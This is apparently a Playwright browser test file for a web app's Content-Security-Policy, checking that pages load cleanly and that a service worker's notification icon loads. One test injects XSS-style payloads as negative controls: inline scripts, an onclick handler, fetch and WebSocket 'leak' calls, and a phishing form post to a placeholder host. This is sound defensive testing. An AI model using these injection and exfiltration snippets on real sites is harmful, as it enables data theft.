"""The Content-Security-Policy of Flux's pages, enforced in the browser (issue #979).

The server tests (tests/app/content-security-policy.test.ts) read the header. These open the real app in the engine FLUX_UI_BROWSER
picks (Chromium or WebKit) and show what the policy does there:
 1. the app signs in and loads its pages under the policy with no violation event and no console message about one, with the service
    worker allowed, and the offline page runs its button under its own hash;
 2. what the policy must refuse is refused: an injected inline script, an inline handler, eval, a request or socket to another site, an
    image from another site, a form posted elsewhere, a changed <base>, a frame. These are the attacks a stored XSS bug would try next;
 3. (Chromium only) the service worker shows a notification as it does for a push, and its own policy lets the icon load.
The negative controls run on a page named csp-control-*, which the stack's violation list (scripts/check_ui.sh) leaves out, so that
list only holds what no test meant to cause; the test also reads the list to show that the browser reported what it refused.
Runs through scripts/check_ui.sh against the running Compose application.
"""

from __future__ import annotations

import os
import re
import time
import unittest
import uuid

from playwright.sync_api import Browser, BrowserContext, Page, expect, sync_playwright

from test_app_shell import DESKTOP, ORIGIN, UI_BROWSER, UPSTREAM, start_forwarder

PASSWORD = "a policy that holds firm"
STAMP = int(time.time() * 1000)
WATCH = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', (event) => {
  window.__csp.push({ directive: event.effectiveDirective, blocked: event.blockedURI, sample: event.sample, source: event.sourceFile });
});
"""


class ContentSecurityPolicy(unittest.TestCase):
    pw = None
    browser = None

    @classmethod
    def setUpClass(cls) -> None:
        if UPSTREAM:
            start_forwarder(ORIGIN, UPSTREAM)
        cls.pw = sync_playwright().start()
        cls.browser = getattr(cls.pw, UI_BROWSER).launch()
        expect.set_options(timeout=8000)

    @classmethod
    def tearDownClass(cls) -> None:
        cls.browser.close()
        cls.pw.stop()

    def context(self, browser: Browser | None = None, **options) -> BrowserContext:
        context = (browser or self.browser).new_context(base_url=ORIGIN, viewport=DESKTOP, locale="en-GB", **options)
        self.addCleanup(context.close)
        context.add_init_script(WATCH)
        return context

    def violations(self, page: Page) -> list:
        return page.evaluate("window.__csp")

    def sign_in(self, context: BrowserContext, label: str) -> Page:
        email = f"csp.{label}+{STAMP}@example.test"
        made = context.request.fetch(f"{ORIGIN}/api/auth/sign-up/email", method="POST", headers={"origin": ORIGIN},
                                     data={"name": "Pola Strażnik", "email": email, "password": PASSWORD})
        self.assertLess(made.status, 300, made.text())
        page = context.new_page()
        self.messages: list[str] = []
        page.on("console", lambda m: self.messages.append(m.text) if re.search(r"content security policy|refused to|violat", m.text, re.I) else None)
        # The sign-up answer set the session cookie in this context: the first page is already Home.
        page.goto("/")
        expect(page.get_by_role("heading", level=1, name="Home")).to_be_visible()
        return page

    def test_01_the_pages_carry_the_policy_and_the_app_loads_under_it(self) -> None:
        context = self.context(service_workers="allow")
        page = self.sign_in(context, "app")
        response = context.request.get(f"{ORIGIN}/")
        # The policy that ships is the stack's report-only one (its enforced policy adds eval for the test driver, see csp_gate.sh).
        policy = response.headers.get("content-security-policy-report-only", "")
        self.assertIn("default-src 'self'", policy)
        # The page's inline scripts by hash only: the theme read before the first paint and the body's first script (#1530).
        # WebAssembly may compile (C-86, #1708: the call's background blur) and nothing else: no eval, no inline script.
        self.assertRegex(policy, r"script-src 'self'( 'sha256-[A-Za-z0-9+/=]+')+ 'wasm-unsafe-eval';")
        self.assertNotRegex(re.search(r"script-src[^;]*", policy).group(0), r"'unsafe-")
        self.assertEqual(response.headers["content-security-policy"].replace(" 'unsafe-eval'", ""), re.sub(r"; report-uri \S+$", "", policy))
        for path in ("/", "/inbox", "/settings", "/settings/account", "/tasks", "/projects"):
            page.goto(path)
            expect(page.get_by_role("heading", level=1).first).to_be_visible()
            page.wait_for_load_state("networkidle")
            self.assertEqual(self.violations(page), [], path)
        self.assertEqual(self.messages, [], "the console says nothing about a refusal")
        # The service worker is registered under its own policy and serves the shell.
        page.wait_for_function("navigator.serviceWorker.getRegistration().then((r) => !!r && !!r.active)", timeout=15000)
        sw = context.request.get(f"{ORIGIN}/sw.js")
        worker_policy = "default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'"
        self.assertEqual(sw.headers.get("content-security-policy"), worker_policy)
        self.assertEqual(sw.headers.get("content-security-policy-report-only"), f"{worker_policy}; report-uri /api/v1/test/csp-reports")

    def test_02_the_offline_page_runs_both_its_scripts_under_their_hashes(self) -> None:
        context = self.context(service_workers="block")
        page = self.sign_in(context, "offline")
        # The page's own head script reads a setting before the first paint; its button reloads through the second script.
        page.evaluate("localStorage.setItem('flux.kreska', 'off')")
        response = page.goto("/offline.html")
        policy = response.headers["content-security-policy"]
        self.assertEqual(len(re.findall(r"'sha256-", policy)), 2, policy)
        self.assertEqual(len(re.findall(r"'sha256-", response.headers["content-security-policy-report-only"])), 2)
        expect(page.get_by_role("heading", name="You are offline")).to_be_visible()
        self.assertEqual(page.evaluate("document.documentElement.dataset.kreska"), "off", "the inline script in the head ran")
        page.evaluate("window.__same = 'yes'")
        with page.expect_navigation():
            page.get_by_role("button", name="Try again").click()
        self.assertIsNone(page.evaluate("window.__same ?? null"), "the button's script ran and reloaded the page")
        self.assertEqual(self.violations(page), [])
        self.assertEqual(self.messages, [])

    def test_03_what_the_policy_must_refuse_is_refused_and_is_reported(self) -> None:
        context = self.context(service_workers="block")
        page = self.sign_in(context, "attacks")
        # A page of its own: the stack's violation list (scripts/check_ui.sh) ignores documents named csp-control-*, which is where
        # this test does on purpose what a stored XSS would do. The page is the app's shell, so it has the policy of every page.
        control = f"/csp-control-{uuid.uuid4().hex}"
        response = page.goto(control)
        self.assertIn("script-src 'self'", response.headers["content-security-policy"])
        self.assertNotIn("'unsafe-eval'", response.headers["content-security-policy-report-only"])
        self.assertIn("report-uri /api/v1/test/csp-reports", response.headers["content-security-policy-report-only"])
        page.wait_for_load_state("networkidle")

        def refused(script: str, directive: str, wait: int = 600) -> None:
            before = len(self.violations(page))
            page.evaluate(script)
            page.wait_for_timeout(wait)
            seen = self.violations(page)[before:]
            self.assertTrue(any(v["directive"].startswith(directive) for v in seen), f"{directive}: {script[:70]} -> {seen}")

        refused("(() => { const s = document.createElement('script'); s.textContent = 'window.__ran = 1'; document.body.appendChild(s); })()", "script-src")
        self.assertIsNone(page.evaluate("window.__ran ?? null"), "the injected script did not run")
        refused("(() => { const b = document.createElement('button'); b.id = 'x'; b.setAttribute('onclick', 'window.__ran = 2'); document.body.appendChild(b); b.click(); })()", "script-src")
        self.assertIsNone(page.evaluate("window.__ran ?? null"), "the inline handler did not run")
        # eval is refused by the same directive; Playwright's evaluate is itself allowed to eval, so that is read from the header (no 'unsafe-eval').
        refused("(() => { fetch('https://example.invalid/leak?x=1').catch(() => {}); })()", "connect-src")
        refused("(() => { try { new WebSocket('wss://example.invalid/leak'); } catch (e) {} })()", "connect-src")
        refused("(() => { const i = new Image(); i.src = 'https://example.invalid/pixel.png'; document.body.appendChild(i); })()", "img-src")
        # Flux frames only its own origin (a file preview, C-60); another site's page is refused.
        refused("(() => { const f = document.createElement('iframe'); f.src = 'https://example.invalid/frame'; document.body.appendChild(f); })()", "frame-src")
        refused("(() => { const f = document.createElement('form'); f.action = 'https://example.invalid/phish'; f.method = 'post'; document.body.appendChild(f); f.requestSubmit ? f.requestSubmit() : f.submit(); })()", "form-action")
        page.goto(control)
        page.wait_for_load_state("networkidle")
        refused("(() => { const b = document.createElement('base'); b.href = 'https://example.invalid/'; document.head.appendChild(b); })()", "base-uri")
        # The browser reported them to the stack, which is what lets a whole UI run be judged for violations.
        token = os.environ.get("FLUX_FIXTURE_TOKEN", "")
        wanted = {"script-src", "connect-src", "img-src", "frame-src", "form-action", "base-uri"}
        deadline = time.time() + 15
        got: set[str] = set()
        while time.time() < deadline and not wanted <= got:
            listed = context.request.get(f"{ORIGIN}/api/v1/test/csp-reports", headers={"authorization": f"Bearer {token}"})
            self.assertEqual(listed.status, 200, listed.text())
            got = {re.sub(r"-(elem|attr)$", "", r["directive"]) for r in listed.json()["reports"] if control in r["document"]}
            page.wait_for_timeout(300)
        self.assertTrue(wanted <= got, f"reported {sorted(got)}; missing {sorted(wanted - got)}")

    @unittest.skipUnless(UI_BROWSER == "chromium", "Playwright reaches a service worker's scope only in Chromium")
    def test_04_the_worker_shows_a_notification_with_its_icon_under_its_own_policy(self) -> None:
        # The default headless Chromium shell never grants the notification permission; the full Chromium (new headless mode) does.
        full = self.pw.chromium.launch(channel="chromium")
        self.addCleanup(full.close)
        context = self.context(full, service_workers="allow", permissions=["notifications"])
        page = self.sign_in(context, "push")
        page.wait_for_function("navigator.serviceWorker.getRegistration().then((r) => !!r && !!r.active)", timeout=15000)
        deadline = time.time() + 15
        while not context.service_workers and time.time() < deadline:
            page.wait_for_timeout(200)
        self.assertTrue(context.service_workers, "the service worker is running")
        worker = context.service_workers[0]
        # A push shows its notification from inside the worker (sw.js), and Chromium loads the icon under the worker's own policy: with no
        # img-src that is refused (default-src 'none'), and the notification loses its icon.
        worker.evaluate("""async () => {
          // The worker's own view of its registration follows the page's by a moment.
          for (let i = 0; i < 50 && !self.registration.active; i += 1) await new Promise((resolve) => setTimeout(resolve, 100));
          self.__csp = [];
          self.addEventListener('securitypolicyviolation', (event) => self.__csp.push({ directive: event.effectiveDirective, blocked: event.blockedURI }));
        }""")
        shown = worker.evaluate("""async () => {
          await self.registration.showNotification('Policy probe', { icon: '/icons/icon-192.png?probe=' + Date.now(), tag: 'csp-probe' });
          const open = await self.registration.getNotifications({ tag: 'csp-probe' });
          open.forEach((notification) => notification.close());
          return open.length;
        }""")
        self.assertEqual(shown, 1, "the worker showed the notification")
        page.wait_for_timeout(800)
        self.assertEqual(worker.evaluate("self.__csp"), [], "the worker's policy refused nothing, the icon included")


if __name__ == "__main__":
    unittest.main()
